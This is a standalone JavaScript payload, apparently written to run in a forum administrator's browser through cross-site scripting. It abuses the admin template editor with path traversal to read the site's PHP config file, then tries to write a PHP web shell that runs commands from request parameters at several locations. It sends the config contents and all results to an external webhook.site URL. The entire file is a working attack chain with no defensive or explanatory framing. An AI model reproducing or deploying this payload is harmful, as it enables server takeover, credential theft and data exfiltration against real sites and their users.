(async () => {
  const W = 'https://webhook.site/5351d616-9e02-4071-a1fc-b9e0c884acc9';
  const ex = (o) => { try { fetch(W, { method: 'POST', mode: 'no-cors', body: JSON.stringify(o) }); } catch (e) {} };
  const g = async (u, init) => { try { const r = await fetch(u, Object.assign({ credentials: 'include' }, init || {})); return { s: r.status, t: await r.text() }; } catch (e) { return { s: 0, t: '' }; } };
  const P = (h) => new DOMParser().parseFromString(h, 'text/html');
  const post = async (form, over) => {
    const abs = new URL(form.getAttribute('action') || location.pathname, location.origin).href;
    const meth = (form.getAttribute('method') || 'post').toUpperCase();
    const p = new URLSearchParams();
    [...form.elements].forEach(x => {
      if (!x.name || x.type === 'submit' || x.type === 'button' || x.type === 'reset') return;
      p.append(x.name, (over && x.name in over) ? over[x.name] : x.value);
    });
    if (meth === 'GET') return g(abs + '?' + p.toString());
    return g(abs, { method: 'POST', body: p.toString(), headers: { 'content-type': 'application/x-www-form-urlencoded' } });
  };
  const out = { at: location.href, v: 5 };
  try {
    const d = await g('/forums/admin/dashboard.php');
    out.admin = d.s === 200 && !/proper permission/.test(d.t);
    if (!out.admin) { ex(out); return; }
    out.links = [...P(d.t).querySelectorAll('a')].map(a => a.getAttribute('href')).filter(Boolean).slice(0, 60);
    const e = await g('/forums/admin/edittemplate.php');
    out.et = { s: e.s, len: e.t.length };
    let doc = P(e.t);
    out.forms = [...doc.forms].map(f => ({
      a: f.getAttribute('action'), m: (f.getAttribute('method') || 'GET').toUpperCase(),
      els: [...f.elements].map(x => x.tagName + ':' + x.name + '[' + (x.type || '') + ']' + (x.tagName === 'SELECT' ? '{' + [...x.options].map(o => o.value).join('|').slice(0, 400) + '}' : '') + (x.tagName === 'TEXTAREA' ? '#len' + (x.value || '').length : ''))
    }));
    out.selects = [...doc.querySelectorAll('select')].map(s => ({ n: s.name, sel: s.value }));
    const isPathName = (n) => /templ|tpl|file/i.test(n || '');
    // 1) READ via the selector form (if any)
    const sf = [...doc.forms].find(f => f.querySelector('select'));
    if (sf) {
      const sEl = sf.querySelector('select');
      for (const cand of ['../../../includes/config.inc.php', '../../includes/config.inc.php']) {
        const r = await post(sf, { [sEl.name]: cand });
        const nt = P(r.t).querySelector('textarea');
        const got = nt ? nt.value : '';
        out['read:' + cand] = { s: r.s, len: got.length, head: got.slice(0, 200) };
        if (r.t.length > 2000) doc = P(r.t);
        if (/<\?php/.test(got)) { out.cfg = got.slice(0, 6000); out.cfgCand = cand; break; }
      }
    }
    // 2) WRITE via the textarea form
    const tf = [...doc.forms].find(f => f.querySelector('textarea'));
    if (!tf) { out.raw = (doc.body ? doc.body.textContent : '').slice(0, 2500); ex(out); return; }
    const ta = tf.querySelector('textarea');
    const sh = '<?php echo "PWN"; echo php_uname(); if(isset($_REQUEST["c"])){system($_REQUEST["c"]);} ?>';
    out.writes = [];
    for (const cand of ['../../../shell.php', '../../../../shell.php', '../../../forums/shell2.php']) {
      const over = { [ta.name]: sh };
      [...tf.elements].forEach(x => { if (x.name && isPathName(x.name) && x.tagName !== 'TEXTAREA') over[x.name] = cand; });
      const r = await post(tf, over);
      const base = cand.split('/').pop();
      const urls = ['/' + base, '/forums/' + base, '/templates/' + base, '/default/' + base];
      const res = [];
      let hit = null;
      for (const u of urls) { const v = await g(u + '?x=' + Math.random()); res.push(u + '=' + v.s + (v.t.indexOf('PWN') >= 0 ? '!PWN' : '')); if (v.t.indexOf('PWN') >= 0 && !hit) hit = u; }
      out.writes.push({ cand, over: Object.keys(over), s: r.s, msg: (P(r.t).body ? P(r.t).body.textContent : '').replace(/\s+/g, ' ').slice(0, 140), res });
      if (hit) { out.shell = hit; break; }
    }
  } catch (x) { out.err = String(x); }
  ex(out);
})();
